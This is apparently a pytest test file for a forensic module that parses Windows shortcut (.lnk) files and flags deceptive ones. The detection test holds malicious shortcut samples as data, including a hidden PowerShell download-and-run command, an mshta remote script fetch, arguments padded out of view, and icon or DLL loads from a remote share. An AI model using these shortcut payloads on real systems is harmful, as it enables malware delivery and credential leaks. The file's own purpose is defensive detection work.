from __future__ import annotations

import pytest
from shortcuts import lnk, panel, way

from eviforge.modules.program import ProgramModule

CMD, SHELL = "C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


def test_a_shortcut_tells_where_it_leads_and_where_it_was_made(look) -> None:
    result = look(ProgramModule, ("plans.lnk", lnk("E:\\Pläne\\今年.docx", computer="front-desk", drive=(2, 0x1234ABCD, "KINGSTON"))))
    assert result["summary"] == "Shortcut to E:\\Pläne\\今年.docx on the removable drive KINGSTON, made on front-desk"
    assert (result["drive"], result["hardware_address"]) == ({"kind": "removable drive", "label": "KINGSTON", "serial": "1234-ABCD"}, "00:0c:29:aa:bb:cc")
    assert (result["made"], result["opened"], result["changed"]) == ("2023-11-14T21:00:00+00:00", None, "2023-11-14T21:01:00+00:00")
    assert [event["time"] for event in result["events"]] == [result["made"], result["changed"]]
    assert result["findings"] == []


@pytest.mark.parametrize("version", [3, 7, 8, 9])
def test_the_long_name_is_read_from_every_version_of_windows(look, version: int) -> None:
    result = look(ProgramModule, ("plans.lnk", lnk(steps=way("C:\\", "Users", "Zoë", "A plan with a long name.docx", version=version))))
    assert result["target"] == "C:\\Users\\Zoë\\A plan with a long name.docx"


def test_a_target_on_another_computer_keeps_its_share(look) -> None:
    result = look(ProgramModule, ("plans.lnk", lnk("\\\\server\\team\\plan.docx", icon="\\\\server\\team\\plan.ico")))
    assert (result["target"], result["drive"]["label"], result["findings"]) == ("\\\\server\\team\\plan.docx", "\\\\server\\team", [])


@pytest.mark.parametrize(("name", "link"), [
    ("Command Prompt.lnk", lnk(CMD, environment="%windir%\\system32\\cmd.exe")),
    ("Windows PowerShell.lnk", lnk(SHELL)),
    ("Developer Command Prompt.lnk", lnk(CMD, '/k "C:\\Program Files\\Build Tools\\vcvars64.bat"', environment="%comspec%")),
    ("Control Panel.lnk", lnk("C:\\Windows\\System32\\rundll32.exe", "shell32.dll,Control_RunDLL")),
    ("Date and time.lnk", lnk(steps=panel("C:\\Windows\\System32\\timedate.cpl"))),
    # Windows writes this name itself when somebody opens the document.
    ("plan.pdf.lnk", lnk("C:\\Users\\sam\\plan.pdf")),
])
def test_ordinary_shortcuts_are_no_finding(look, name: str, link: bytes) -> None:
    assert look(ProgramModule, (name, link))["findings"] == []


@pytest.mark.parametrize(("name", "link", "level", "title"), [
    ("invoice.lnk", lnk(SHELL, "-w hidden -c iex (iwr https://files.example.net/a)"), "high", "invoice.lnk starts a command, not a document"),
    ("photos.lnk", lnk(CMD, "/c start photos.vbs & start explorer photos"), "high", "photos.lnk starts a command, not a document"),
    ("report.lnk", lnk("C:\\Windows\\System32\\mshta.exe", "https://files.example.net/a.hta"), "high", "report.lnk starts a command, not a document"),
    ("backup.lnk", lnk(CMD, "/c robocopy C:\\a D:\\a"), "medium", "backup.lnk starts a command"),
    ("notes.lnk", lnk("C:\\Tools\\view.exe", " " * 260 + "/run payload"), "high", "notes.lnk hides a part of its target"),
    ("prices.lnk", lnk("C:\\Tools\\view.exe", environment="%temp%\\prices.exe"), "medium", "prices.lnk names two different targets"),
    ("team.lnk", lnk("C:\\Users\\sam\\team", icon="\\\\198.51.100.7\\share\\folder.ico"), "high", "team.lnk takes its picture from another computer"),
    ("setup.lnk", lnk(steps=panel("\\\\198.51.100.7\\share\\a.dll")), "critical", "setup.lnk starts a program without being opened"),
    ("invoice.pdf.lnk", lnk("C:\\Windows\\System32\\calc.exe"), "high", "invoice.pdf.lnk hides what it is"),
])
def test_dishonest_shortcuts_are_found(look, name: str, link: bytes, level: str, title: str) -> None:
    assert [(item["severity"], item["title"]) for item in look(ProgramModule, (name, link))["findings"]] == [(level, title)]


def test_half_a_shortcut_ends_in_a_clean_message(look) -> None:
    link = lnk("E:\\plan.docx", "one two", steps=way("E:\\", "plan.docx"), icon="C:\\a.ico", environment="%a%\\plan.docx", computer="front-desk")
    for size in range(24, len(link), 5):
        try:
            assert look(ProgramModule, ("plan.lnk", link[:size]))["summary"].startswith("Shortcut to")
        except ValueError as error:
            assert str(error).startswith("The shortcut is damaged")
